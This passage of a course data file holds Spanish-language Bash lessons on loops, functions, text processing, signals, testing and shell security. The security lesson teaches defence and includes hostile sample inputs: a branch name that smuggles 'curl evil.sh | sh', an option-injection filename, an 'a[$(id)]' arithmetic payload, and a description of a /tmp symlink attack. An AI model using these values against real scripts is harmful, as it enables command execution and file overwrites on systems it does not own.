          text: "El patrón correcto para leer un archivo es `while IFS= read -r linea`. `IFS=` evita que se recorten los espacios iniciales y finales; `-r` evita que las barras invertidas se interpreten. Añade `|| [[ -n $linea ]]` para no perder una última línea sin salto final. Para campos, ajusta `IFS` solo para el `read`.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`while IFS= read -r linea || [[ -n $linea ]]; do
  [[ -z $linea || $linea == \#* ]] && continue   # vacías y comentarios
  printf '> %s\n' "$linea"
done < servidores.txt

while IFS=: read -r usuario _ uid _ _ home shell; do
  (( uid >= 1000 )) && echo "$usuario $home"
done < /etc/passwd`,
        },
        {
          type: "p",
          text: "Si el cuerpo del bucle ejecuta comandos que leen stdin (como `ssh` o `ffmpeg`), se «comerán» el resto del archivo. Usa `ssh -n`, redirige `< /dev/null` en ese comando o lee el archivo desde otro descriptor: `while read -r h <&3; do ...; done 3< hosts.txt`.",
        },
        {
          type: "p",
          text: "Por último, piensa en el rendimiento: un bucle de Bash que lanza `grep`, `cut` o `sed` en cada iteración crea miles de procesos y puede tardar minutos con archivos que `awk` procesaría en una fracción de segundo. Usa bucles para orquestar acciones (copiar, desplegar, reintentar) y herramientas de texto para transformar datos en bloque.",
        },
      ],
      keyTakeaways: [
        "`if` ejecuta comandos y mira su código de salida; `[[ ]]` y `(( ))` son comandos especiales.",
        "Usa `[[ ]]` en Bash, `(( ))` para aritmética y `case` para comparar contra varios patrones.",
        "En `=~`, la regex va sin comillas, idealmente en una variable; los grupos quedan en `BASH_REMATCH`.",
        "Lee archivos con `while IFS= read -r linea || [[ -n $linea ]]` y cuida los comandos que consumen stdin.",
      ],
    },
    {
      slug: "bash-funciones-argumentos-y-opciones",
      title: "Funciones, argumentos y opciones de línea de comandos",
      summary:
        "Organiza tus scripts en funciones, maneja \"$@\" correctamente, devuelve valores sin trucos y parsea opciones con getopts como una herramienta seria.",
      skillId: "bash",
      level: "intermedio",
      minutes: 18,
      module: "Intermedio",
      blocks: [
        {
          type: "p",
          text: "Un script de 300 líneas sin funciones es imposible de leer y de probar. Las funciones de Bash se comportan como **pequeños comandos**: reciben argumentos posicionales, escriben en stdout y stderr y terminan con un código de salida. No devuelven valores como en otros lenguajes, y tratarlas como tal es la fuente de muchos errores.",
        },
        { type: "h2", text: "Definir y llamar funciones" },
        {
          type: "code",
          lang: "bash",
          code: sh`log() {
  printf '%s [%s] %s\n' "$(date -u +%FT%TZ)" "$1" "\${*:2}" >&2
}

respaldar() {
  local origen=$1 destino=$2
  local marca
  marca=$(date +%Y%m%d-%H%M%S)
  log INFO "respaldando $origen"
  tar -czf "$destino/backup-$marca.tar.gz" -C "$origen" .
}

respaldar /var/www /backups`,
        },
        {
          type: "list",
          items: [
            "Dentro de la función, `$1`, `$2`... son sus argumentos, `$#` cuántos hay y `\"$@\"` todos ellos preservando cada uno. `$0` sigue siendo el nombre del script.",
            "Declara las variables con `local`. Sin `local`, son globales y una función puede pisar variables de quien la llama.",
            "Bash tiene **alcance dinámico**: una función ve las variables locales de la función que la llamó. Útil a veces, sorprendente casi siempre.",
          ],
        },
        { type: "h2", text: "\"$@\" frente a $* y $@" },
        {
          type: "code",
          lang: "bash",
          code: sh`mostrar() { printf '<%s>\n' "$@"; }
envoltorio() {
  mostrar "$@"   # <uno> <dos tres>     ← correcto: reenvía tal cual
  mostrar $@     # <uno> <dos> <tres>   ← divide en palabras
  mostrar "$*"   # <uno dos tres>       ← todo en un argumento
}
envoltorio uno "dos tres"`,
          caption: "Para reenviar argumentos a otro comando, usa siempre \"$@\".",
        },
        { type: "h2", text: "Devolver resultados" },
        {
          type: "p",
          text: "`return N` solo fija el código de salida (0–255): úsalo para éxito o fallo, no para datos. Para devolver datos, **escríbelos en stdout** y captúralos con `$(...)`. Para devolver varios valores o arrays sin subshells, usa una referencia de nombre con `local -n`. Y recuerda que los mensajes de log van a stderr para no contaminar la salida capturada.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`es_entero() { [[ $1 =~ ^-?[0-9]+$ ]]; }   # el código del último comando es el resultado

version_actual() { git describe --tags --abbrev=0; }
v=$(version_actual)

partir() {           # partir "a,b,c" resultado  → llena el array resultado
  local -n _salida=$2
  IFS=, read -r -a _salida <<< "$1"
}
partir "web,api,worker" servicios
echo "\${#servicios[@]}"   # 3`,
        },
        { type: "h2", text: "Opciones con getopts" },
        {
          type: "p",
          text: "Para opciones cortas, el builtin `getopts` es portable y robusto. La cadena de opciones lista las letras válidas; los dos puntos tras una letra indican que lleva valor y los dos puntos iniciales activan el modo silencioso para que tú controles los mensajes. Tras el bucle, `shift $((OPTIND - 1))` deja en `$@` solo los argumentos posicionales.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`#!/usr/bin/env bash
set -euo pipefail

uso() {
  cat <<EOF
Uso: \${0##*/} [-n] [-e entorno] <servicio>...
  -e  entorno de destino (por defecto: staging)
  -n  simulación: muestra lo que haría
  -h  esta ayuda
EOF
}

main() {
  local entorno=staging simulacion=false opt
  while getopts ':e:nh' opt; do
    case $opt in
      e) entorno=$OPTARG ;;
      n) simulacion=true ;;
      h) uso; return 0 ;;
      :) echo "falta el valor de -$OPTARG" >&2; uso >&2; return 2 ;;
      ?) echo "opción inválida: -$OPTARG" >&2; uso >&2; return 2 ;;
    esac
  done
  shift $(( OPTIND - 1 ))
  (( $# > 0 )) || { uso >&2; return 2; }

  local svc
  for svc in "$@"; do
    if $simulacion; then
      echo "[simulación] desplegaría $svc en $entorno"
    else
      ./deploy-one.sh "$entorno" "$svc"
    fi
  done
}

main "$@"`,
          caption: "El patrón `main \"$@\"` al final deja todo el flujo dentro de funciones.",
        },
        {
          type: "callout",
          tone: "tip",
          text: "`getopts` no soporta opciones largas como `--entorno`. Si las necesitas, haz un bucle `while (( $# )); do case $1 in ...; esac; shift; done` a mano. Evita `getopt` (sin s) de versiones antiguas: no maneja bien los espacios.",
        },
        { type: "h2", text: "Bibliotecas con source" },
        {
          type: "p",
          text: "`source archivo.sh` (o `. archivo.sh`) ejecuta el archivo en la shell actual, así que sus funciones y variables quedan disponibles. Es la forma de compartir utilidades como `log` o `die` entre scripts. Resuelve la ruta respecto al propio script, no al directorio actual, con `\"$(dirname \"${BASH_SOURCE[0]}\")\"`. Y protege el punto de entrada para que el archivo pueda importarse en tests sin ejecutarse: `[[ ${BASH_SOURCE[0]} == \"$0\" ]] && main \"$@\"`.",
        },
      ],
      keyTakeaways: [
        "Las funciones son mini comandos: argumentos posicionales, stdout para datos, stderr para logs y un código de salida.",
        "Declara todo con `local` y reenvía argumentos siempre con `\"$@\"`.",
        "`return` es para éxito/fallo; devuelve datos por stdout o con `local -n`.",
        "Parsea opciones con `getopts` y estructura el script con `main \"$@\"`.",
      ],
    },

    // ───────────────────────────── Avanzado ─────────────────────────────
    {
      slug: "bash-procesamiento-de-texto-grep-sed-awk",
      title: "Procesamiento de texto con grep, sed y awk",
      summary:
        "Filtra con grep, transforma con sed y agrega con awk: el trío que convierte logs y CSV en respuestas en segundos, sin escribir un programa.",
      skillId: "bash",
      level: "avanzado",
      minutes: 22,
      module: "Avanzado",
      blocks: [
        {
          type: "p",
          text: "Gran parte del trabajo diario en una terminal es responder preguntas sobre texto: ¿cuántos 500 hubo en la última hora?, ¿qué endpoints son más lentos?, ¿en qué archivos aparece esta variable? Tres herramientas cubren casi todo: **grep** para filtrar líneas, **sed** para editarlas y **awk** para tratarlas como registros con campos. Bien combinadas, sustituyen a muchos scripts de Python de usar y tirar.",
        },
        { type: "h2", text: "grep: filtrar líneas" },
        {
          type: "code",
          lang: "bash",
          code: sh`grep -n 'ERROR' app.log              # con número de línea
grep -i 'timeout' app.log            # sin distinguir mayúsculas
grep -v '^#' nginx.conf | grep -v '^$'   # quitar comentarios y vacías
grep -E 'status=(5[0-9]{2})' app.log # regex extendida
grep -F '[req-42]' app.log           # texto literal, sin regex
grep -o 'user_id=[0-9]*' app.log | sort -u   # solo la parte que coincide
grep -rn --include='*.py' 'os.system' src/   # recursivo por tipo
grep -c 'Failed password' /var/log/auth.log  # contar líneas
grep -A2 -B1 'Traceback' app.log     # contexto: 1 antes, 2 después`,
        },
        {
          type: "p",
          text: "`grep` devuelve 0 si encontró algo, 1 si no y 2 ante errores, lo que lo hace perfecto para condiciones con `-q`. En repositorios grandes, `ripgrep` (`rg`) es mucho más rápido y respeta `.gitignore`, pero `grep` está en cualquier servidor e imagen mínima.",
        },
        { type: "h2", text: "sed: editar flujos" },
        {
          type: "p",
          text: "`sed` aplica comandos de edición a cada línea. El más usado es la sustitución `s/patrón/reemplazo/flags`. Puedes elegir otro delimitador si el patrón tiene barras (`s|/usr/local|/opt|`). En el reemplazo, `&` es todo lo encontrado y `\\1` el primer grupo. Con `-E` usas regex extendidas.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`sed 's/http:/https:/g' urls.txt
sed -E 's/([0-9]{4})-([0-9]{2})-([0-9]{2})/\3\/\2\/\1/' fechas.txt  # 2026-12-15 → 15/12/2026
sed -n '10,20p' archivo.txt          # imprimir solo las líneas 10 a 20
sed '/^#/d; /^$/d' config.ini        # borrar comentarios y vacías
sed -i.bak 's/^PermitRootLogin .*/PermitRootLogin no/' /etc/ssh/sshd_config
sed -n '/BEGIN CERT/,/END CERT/p' bundle.pem   # rango entre patrones`,
          caption: "`-i.bak` edita en el sitio guardando una copia; en macOS (BSD sed) `-i` exige argumento: usa `-i ''`.",
        },
        { type: "h2", text: "awk: campos, condiciones y agregación" },
        {
          type: "p",
          text: "`awk` lee cada línea, la divide en campos (`$1`, `$2`... y `$0` la línea entera) y ejecuta las reglas `patrón { acción }` que coinciden. `NR` es el número de línea, `NF` el número de campos y `-F` cambia el separador. Tiene variables, arrays asociativos, `printf` y aritmética de punto flotante: es un lenguaje completo diseñado para informes.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`# Formato: IP - - [fecha] "GET /ruta HTTP/1.1" status bytes tiempo
awk '$9 >= 500 { n++ } END { print n + 0, "errores 5xx" }' access.log

# Latencia media y máxima por endpoint (campo 7 = ruta, último campo = segundos)
awk '{
  suma[$7] += $NF; cuenta[$7]++
  if ($NF > max[$7]) max[$7] = $NF
}
END {
  for (r in suma) printf "%-30s %6d %8.3f %8.3f\n", r, cuenta[r], suma[r] / cuenta[r], max[r]
}' access.log | sort -k3,3nr | head -n 10

# CSV simple: total por cliente, saltando la cabecera
awk -F, 'NR > 1 { total[$2] += $4 } END { for (c in total) print c, total[c] }' ventas.csv

# Pasar variables de la shell de forma segura
awk -v umbral="$UMBRAL" '$3 > umbral' metricas.txt`,
        },
        {
          type: "callout",
          tone: "warning",
          text: "Nunca interpoles variables de la shell dentro del programa de awk (`awk \"{ if (\\$3 > $x) ...}\"`): es frágil y una vía de inyección. Usa `-v nombre=valor`. Y recuerda que awk no entiende CSV con comillas y comas dentro de campos: para eso, `mlr` (Miller) o Python.",
        },
        { type: "h2", text: "Componer herramientas" },
        {
          type: "p",
          text: "El poder real aparece al encadenar. `sort` ordena (`-n` numérico, `-r` inverso, `-k` por columna, `-t` separador, `-u` únicos), `uniq -c` cuenta líneas consecutivas iguales (por eso va después de `sort`), `cut -d: -f1` extrae columnas simples, `tr` traduce o borra caracteres y `wc -l` cuenta líneas.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`# Palabras más frecuentes de un texto
tr -cs '[:alpha:]' '\n' < libro.txt | tr '[:upper:]' '[:lower:]' | sort | uniq -c | sort -rn | head

# Shells usadas en el sistema
cut -d: -f7 /etc/passwd | sort | uniq -c | sort -rn`,
        },
        {
          type: "p",
          text: "Dos detalles de producción: fija el locale al ordenar con `LC_ALL=C sort` para resultados reproducibles y rápidos (en `es_ES.UTF-8` el orden y el separador decimal cambian), y para JSON usa `jq` en lugar de regex: `kubectl get pods -o json | jq -r '.items[].metadata.name'`. Parsear JSON con `grep` funciona hasta el día en que el campo cambia de línea.",
        },
      ],
      keyTakeaways: [
        "grep filtra (`-E`, `-F`, `-o`, `-v`, `-r`), sed edita (`s///`, `-n p`, `d`) y awk agrega por campos.",
        "En awk, `NR`, `NF`, `-F` y los arrays asociativos resuelven la mayoría de informes en una línea.",
        "Pasa variables a awk con `-v`, nunca interpolándolas en el programa.",
        "Ordena con `LC_ALL=C` para resultados reproducibles y usa `jq` para JSON.",
      ],
    },
    {
      slug: "bash-procesos-senales-y-trap",
      title: "Procesos, señales y limpieza con trap",
      summary:
        "Lanza trabajos en segundo plano, espera y limita su concurrencia, maneja señales con trap y garantiza la limpieza aunque tu script falle.",
      skillId: "bash",
      level: "avanzado",
      minutes: 20,
      module: "Avanzado",
      blocks: [
        {
          type: "p",
          text: "Un script de shell es, sobre todo, un orquestador de procesos. Saber lanzar trabajos en paralelo, esperarlos, propagar sus fallos y reaccionar a señales como Ctrl+C o el `SIGTERM` de un orquestador marca la diferencia entre un script que deja basura y procesos huérfanos y otro que se comporta como un buen ciudadano del sistema.",
        },
        { type: "h2", text: "Segundo plano, $! y wait" },
        {
          type: "code",
          lang: "bash",
          code: sh`./servidor-mock.sh &        # lanzar en segundo plano
pid_mock=$!                  # PID del último proceso en background
./tests-integracion.sh
kill "$pid_mock"
wait "$pid_mock" 2>/dev/null || true

# Paralelismo con propagación de errores
pids=()
for region in us-east-1 eu-west-1 sa-east-1; do
  ./desplegar.sh "$region" > "logs/$region.log" 2>&1 &
  pids+=( "$!" )
done
fallos=0
for pid in "\${pids[@]}"; do
  wait "$pid" || (( fallos++ )) || true
done
(( fallos == 0 )) || { echo "$fallos despliegues fallaron" >&2; exit 1; }`,
          caption: "`wait PID` devuelve el código de salida de ese proceso; `wait` sin argumentos no lo hace.",
        },
        {
          type: "p",
          text: "Para limitar la concurrencia, Bash 4.3+ tiene `wait -n`, que espera a que termine **cualquiera** de los trabajos. Combinado con un contador, permite mantener N trabajos activos. Para lotes de archivos, `xargs -P` es aún más simple.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`max=4
for img in fotos/*.jpg; do
  while (( $(jobs -rp | wc -l) >= max )); do wait -n; done
  convert "$img" -resize 800x "miniaturas/\${img##*/}" &
done
wait

# Equivalente con xargs: -0 para nombres arbitrarios, -P 4 en paralelo
find fotos -name '*.jpg' -print0 | xargs -0 -P 4 -I{} convert {} -resize 800x miniaturas/`,
        },
        { type: "h2", text: "Señales en pocas palabras" },
        {
          type: "list",
          items: [
            "**SIGINT** (2): Ctrl+C en la terminal.",
            "**SIGTERM** (15): petición educada de terminar; la envían `kill`, systemd, Docker y Kubernetes al detener.",
            "**SIGHUP** (1): la terminal se cerró; muchos demonios la usan para recargar configuración.",
            "**SIGKILL** (9) y **SIGSTOP**: no se pueden capturar ni ignorar. El proceso no tiene opción de limpiar.",
            "**EXIT** y **ERR** no son señales reales sino pseudo-señales de Bash: al salir y cuando falla un comando.",
          ],
        },
        { type: "h2", text: "trap: limpiar siempre" },
        {
          type: "p",
          text: "`trap 'comandos' SEÑALES` registra un manejador. El caso de uso principal es la limpieza: borrar temporales, liberar locks o parar procesos auxiliares. Ponla en `EXIT`, que se ejecuta al terminar por cualquier motivo, incluido un fallo con `set -e`. Para `INT` y `TERM`, sal explícitamente con el código convencional para que quien te llamó sepa que fuiste interrumpido.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`#!/usr/bin/env bash
set -euo pipefail

tmpdir=$(mktemp -d)
pid_tunel=''

limpiar() {
  [[ -n $pid_tunel ]] && kill "$pid_tunel" 2>/dev/null || true
  rm -rf -- "$tmpdir"
}
trap limpiar EXIT
trap 'echo "interrumpido" >&2; exit 130' INT
trap 'echo "terminado por SIGTERM" >&2; exit 143' TERM

ssh -N -L 5433:db.interna:5432 bastion & pid_tunel=$!
sleep 2
pg_dump -h localhost -p 5433 app > "$tmpdir/dump.sql"
gzip -c "$tmpdir/dump.sql" > "backup-$(date +%F).sql.gz"`,
          caption: "El `exit` dentro del trap de INT/TERM dispara después el trap de EXIT, que limpia.",
        },
        {
          type: "callout",
          tone: "info",
          text: "Si tu script es el proceso principal de un contenedor (PID 1), el kernel no aplica la acción por defecto de SIGTERM: sin un `trap` explícito el contenedor ignora `docker stop` hasta que llega el SIGKILL a los 10 segundos. Usa `exec` para ceder el PID 1 a tu aplicación o un init como `tini`.",
        },
        { type: "h2", text: "Timeouts, locks y exec" },
        {
          type: "code",
          lang: "bash",
          code: sh`timeout 30s curl -fsS "$URL"            # mata el comando a los 30 s (código 124)
timeout -k 5s 60s ./migracion.sh        # SIGTERM a los 60 s, SIGKILL 5 s después

exec 9> /var/lock/backup.lock           # evitar ejecuciones solapadas (p.ej. en cron)
flock -n 9 || { echo "ya hay un backup en curso" >&2; exit 0; }

exec gunicorn app:app --bind 0.0.0.0:8000   # reemplaza la shell por el proceso`,
        },
        {
          type: "p",
          text: "`exec comando` no crea un proceso hijo: **reemplaza** la shell por el comando, que hereda el PID y recibe directamente las señales. Es la última línea típica de un `entrypoint.sh` de Docker. `flock` sobre un descriptor abierto garantiza que una tarea programada no se ejecute dos veces a la vez, y el lock se libera solo cuando el proceso termina, incluso si muere de forma abrupta.",
        },
      ],
      keyTakeaways: [
        "`&` lanza en segundo plano, `$!` da el PID y `wait PID` devuelve su código de salida.",
        "Limita la concurrencia con `wait -n` o `xargs -P`.",
        "Limpia siempre en `trap ... EXIT` y sal con 130/143 en INT/TERM.",
        "SIGKILL no se puede capturar; usa `exec` en entrypoints para que tu app reciba las señales.",
      ],
    },

    // ───────────────────────────── En producción ─────────────────────────────
    {
      slug: "bash-buenas-practicas-shellcheck-y-tests",
      title: "Buenas prácticas, ShellCheck y tests para scripts",
      summary:
        "Escribe scripts mantenibles: plantilla base, ShellCheck y shfmt en CI, tests con Bats, logging claro y cuándo dejar Bash por otro lenguaje.",
      skillId: "bash",
      level: "avanzado",
      minutes: 18,
      module: "En producción",
      blocks: [
        {
          type: "p",
          text: "Los scripts de shell acaban sosteniendo despliegues, backups y pipelines de CI. Tratarlos como código de producción significa lo mismo que con cualquier lenguaje: estructura predecible, análisis estático, formato automático, tests y revisión. La buena noticia es que las herramientas existen y son ligeras.",
        },
        { type: "h2", text: "Una plantilla base" },
        {
          type: "code",
          lang: "bash",
          code: sh`#!/usr/bin/env bash
# rotar-backups.sh — conserva los N backups más recientes de un directorio.
# Uso: rotar-backups.sh [-k N] <directorio>
set -Eeuo pipefail
shopt -s nullglob

readonly SCRIPT_NAME=\${0##*/}

log()  { printf '%s %s: %s\n' "$(date -u +%FT%TZ)" "$SCRIPT_NAME" "$*" >&2; }
die()  { log "ERROR: $*"; exit 1; }

main() {
  local conservar=7 opt
  while getopts ':k:h' opt; do
    case $opt in
      k) conservar=$OPTARG ;;
      h) sed -n '2,3p' "$0"; return 0 ;;
      *) die "opción inválida; usa -h" ;;
    esac
  done
  shift $(( OPTIND - 1 ))
  local dir=\${1:?falta el directorio}
  [[ -d $dir ]] || die "no es un directorio: $dir"
  [[ $conservar =~ ^[0-9]+$ ]] || die "-k debe ser un entero"

  local -a backups=( "$dir"/backup-*.tar.gz )
  (( \${#backups[@]} > conservar )) || { log "nada que rotar"; return 0; }
  # Los nombres llevan fecha ISO: el orden del glob es cronológico.
  local -a viejos=( "\${backups[@]:0:\${#backups[@]}-conservar}" )
  log "borrando \${#viejos[@]} backups antiguos"
  rm -f -- "\${viejos[@]}"
}

main "$@"`,
          caption: "Modo estricto, funciones, validación de entradas, logs a stderr y `main \"$@\"`.",
        },
        { type: "h2", text: "ShellCheck y shfmt" },
        {
          type: "p",
          text: "**ShellCheck** detecta cientos de problemas: variables sin comillas (SC2086), `cd` sin comprobar (SC2164), `$?` mal usado, comparaciones que siempre son verdaderas, arrays expandidos como cadenas y más. Cada aviso tiene un código con una página que explica el porqué. **shfmt** formatea el código de forma consistente, igual que Prettier o gofmt. Ambos deberían correr en el editor y en CI.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`shellcheck -x scripts/*.sh       # -x sigue los archivos incluidos con source
shfmt -d -i 2 -ci scripts/       # muestra diferencias de formato (CI)
shfmt -w -i 2 -ci scripts/       # aplica el formato

# Silenciar un aviso concreto, justificándolo, en la línea anterior:
# shellcheck disable=SC2086  # queremos división en palabras: FLAGS viene de una lista fija
gcc $FLAGS main.c`,
        },
        {
          type: "callout",
          tone: "tip",
          text: "Añade un `.shellcheckrc` en la raíz del repositorio (por ejemplo con `external-sources=true`) y un hook de pre-commit con ShellCheck y shfmt. Corregir avisos a medida que aparecen cuesta minutos; hacerlo sobre 50 scripts heredados cuesta días.",
        },
        { type: "h2", text: "Tests con Bats" },
        {
          type: "p",
          text: "**Bats** (Bash Automated Testing System) permite escribir tests con una sintaxis cercana a Bash. `run` ejecuta un comando capturando `$status` y `$output`. Diseña tus scripts para ser testeables: lógica en funciones, entradas por argumentos o stdin y efectos secundarios en directorios que el test pueda controlar.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`#!/usr/bin/env bats
# test/rotar-backups.bats

setup() {
  TMP=$(mktemp -d)
  for d in 01 02 03 04 05; do touch "$TMP/backup-2026-12-$d.tar.gz"; done
}
teardown() { rm -rf "$TMP"; }

@test "conserva los N más recientes" {
  run ./rotar-backups.sh -k 2 "$TMP"
  [ "$status" -eq 0 ]
  [ "$(ls "$TMP" | wc -l)" -eq 2 ]
  [ -e "$TMP/backup-2026-12-05.tar.gz" ]
}

@test "falla con un directorio inexistente" {
  run ./rotar-backups.sh /no/existe
  [ "$status" -eq 1 ]
  [[ $output == *"no es un directorio"* ]]
}`,
        },
        { type: "h2", text: "Hábitos que se notan" },
        {
          type: "list",
          items: [
            "Haz los scripts **idempotentes**: `mkdir -p`, `ln -sfn`, comprobar antes de crear. Volver a ejecutarlos no debe romper nada.",
            "Ofrece un modo `--dry-run` en todo lo destructivo y pide confirmación interactiva solo si stdin es una terminal (`[[ -t 0 ]]`).",
            "Usa rutas absolutas o relativas al script (`${BASH_SOURCE[0]}`), nunca al directorio desde donde se ejecuta.",
            "Documenta el uso en `-h` y en un comentario de cabecera; cualquiera debe poder ejecutarlo sin leer el código.",
          ],
        },
        { type: "h2", text: "Cuándo no usar Bash" },
        {
          type: "p",
          text: "Bash brilla orquestando comandos y manipulando archivos. Cuando necesitas estructuras de datos anidadas, JSON complejo, manejo de errores fino, concurrencia elaborada o más de unas pocas centenas de líneas, un lenguaje como Python o Go será más claro y más fácil de probar. Una regla práctica de muchos equipos: si el script crece por encima de 100–200 líneas o empieza a necesitar arrays de arrays, reescríbelo.",
        },
      ],
      keyTakeaways: [
        "Parte de una plantilla: modo estricto, funciones, `log`/`die`, validación y `main \"$@\"`.",
        "ShellCheck y shfmt en el editor, en pre-commit y en CI.",
        "Escribe tests con Bats y diseña scripts idempotentes con modo `--dry-run`.",
        "Cuando el script necesita estructuras complejas o pasa de ~200 líneas, cámbiate a Python o Go.",
      ],
    },
    {
      slug: "bash-seguridad-en-scripts-de-shell",
      title: "Seguridad en scripts de shell: inyección, globbing y temporales",
      summary:
        "Evita las vulnerabilidades típicas de los scripts: división en palabras, inyección de comandos, opciones falsas, temporales inseguros y secretos.",
      skillId: "bash",
      level: "avanzado",
      minutes: 20,
      module: "En producción",
      blocks: [
        {
          type: "p",
          text: "Los scripts de shell suelen ejecutarse con privilegios (cron de root, pipelines de CI con credenciales, hooks de despliegue) y procesan datos que no controlas: nombres de archivo, ramas de Git, parámetros de webhooks. Esa combinación los convierte en un objetivo clásico. La mayoría de vulnerabilidades vienen de unos pocos patrones; aprender a reconocerlos es fácil.",
        },
        { type: "h2", text: "División en palabras y globbing como vulnerabilidad" },
        {
          type: "p",
          text: "Una variable sin comillas no es solo un bug: es una superficie de ataque. Si un atacante controla un nombre de archivo y tu script hace `rm $archivo`, un nombre como `* -rf` se expandirá en argumentos que nunca pretendiste pasar. Con comillas dobles, el valor siempre llega como un único argumento, sea cual sea su contenido.",
        },
        { type: "h2", text: "Argumentos que parecen opciones" },
        {
          type: "code",
          lang: "bash",
          code: sh`# Un archivo llamado "-rf" o "--checkpoint-action=exec=sh x.sh" es un nombre válido
rm "$archivo"        # si vale "-rf", rm lo interpreta como opción
rm -- "$archivo"     # correcto: -- marca el fin de las opciones
rm ./*               # los globs con ./ nunca empiezan por guion
git checkout -- "$rama_o_ruta"
grep -e "$patron" -- "$archivo"   # -e protege patrones que empiezan por -`,
        },
        { type: "h2", text: "Inyección de comandos" },
        {
          type: "p",
          text: "Hay inyección cuando datos externos llegan a algo que los **vuelve a interpretar como código**: `eval`, `bash -c`, `ssh host \"comando $var\"`, `sh -c` en `find -exec`, plantillas pasadas a `sed` o a `awk`, o `source` de archivos que no controlas. La solución es pasar los datos como argumentos separados, nunca concatenados en una cadena de código.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`# MAL: rama viene de un webhook ("main; curl evil.sh | sh")
eval "git checkout $rama"
ssh deploy@web1 "cd /srv/app && git checkout $rama"

# BIEN: validar con una lista blanca y pasar como argumento
[[ $rama =~ ^[A-Za-z0-9._/-]+$ && $rama != -* ]] || die "rama inválida"
git checkout -- "$rama"
ssh deploy@web1 "cd /srv/app && git checkout -- $(printf '%q' "$rama")"

# MAL: find -exec sh -c con interpolación
find . -name '*.log' -exec sh -c "gzip {}" \;
# BIEN: los nombres llegan como parámetros posicionales
find . -name '*.log' -exec sh -c 'for f; do gzip -- "$f"; done' _ {} +`,
          caption: "`printf '%q'` escapa un valor para que la shell remota lo lea como un único argumento.",
        },
        {
          type: "callout",
          tone: "warning",
          text: "`[[ $x -eq 1 ]]` y `(( x == 1 ))` evalúan el contenido de `x` como expresión aritmética, y Bash permite índices de array con sustitución de comandos dentro: un valor como `a[$(id)]` ejecuta `id`. Valida que sea un número con `[[ $x =~ ^[0-9]+$ ]]` antes de usarlo en aritmética.",
        },
        { type: "h2", text: "Archivos temporales" },
        {
          type: "p",
          text: "Nombres predecibles como `/tmp/backup.$$` permiten a otro usuario del sistema crear antes un enlace simbólico con ese nombre hacia `/etc/passwd`; cuando tu script de root escriba, sobrescribirá el destino. `mktemp` crea el archivo de forma atómica, con nombre aleatorio y permisos `600`.",
        },
        {
          type: "code",
          lang: "bash",
          code: sh`umask 077                        # todo lo que crees será privado
tmp=$(mktemp)                    # /tmp/tmp.k3J9xQ2a
tmpdir=$(mktemp -d)              # directorio privado
trap 'rm -rf -- "$tmp" "$tmpdir"' EXIT

curl -fsS "$URL" -o "$tmp"
sha256sum -c <<< "$SHA_ESPERADO  $tmp"   # verificar antes de usar
install -m 0644 "$tmp" /usr/local/share/app/datos.json`,
        },
        { type: "h2", text: "Secretos" },
        {
          type: "list",
          items: [
            "No pases secretos como argumentos: cualquier usuario del sistema los ve en `ps aux` o `/proc/PID/cmdline`. Usa variables de entorno, archivos con permisos `600` o stdin (`--password-stdin`).",
            "`set -x` imprime cada comando expandido, contraseñas incluidas, en los logs de CI. Desactívalo alrededor de las líneas sensibles con `set +x`.",
            "Lee secretos interactivos con `read -rs` para que no se muestren ni queden en el historial.",
            "No hagas `curl ... | bash` de URLs sin fijar la versión y verificar la suma de comprobación.",
          ],
        },
        { type: "h2", text: "Entorno controlado" },
        {
          type: "p",
          text: "Un script con privilegios hereda el entorno de quien lo invoca. Fija un `PATH` seguro al inicio (`PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`), no confíes en `IFS` ni en variables como `LD_PRELOAD` heredadas y nunca hagas scripts de shell con el bit setuid: Linux lo ignora precisamente porque es imposible hacerlos seguros. Si un usuario necesita ejecutar algo como root, crea una regla concreta en `sudoers` para ese script, con ruta absoluta y sin comodines en los argumentos.",
        },
      ],
      keyTakeaways: [
        "Entrecomilla toda expansión y usa `--` para que los datos nunca se interpreten como opciones.",
        "Nunca construyas código con datos externos (`eval`, `sh -c`, `ssh \"...$var\"`); valida con listas blancas y usa `printf '%q'` si no hay alternativa.",
        "Crea temporales con `mktemp` y `umask 077`, y límpialos con `trap ... EXIT`.",
        "Mantén los secretos fuera de los argumentos y de `set -x`, y fija `PATH` en scripts privilegiados.",
      ],
    },
  ],
};

export default track;
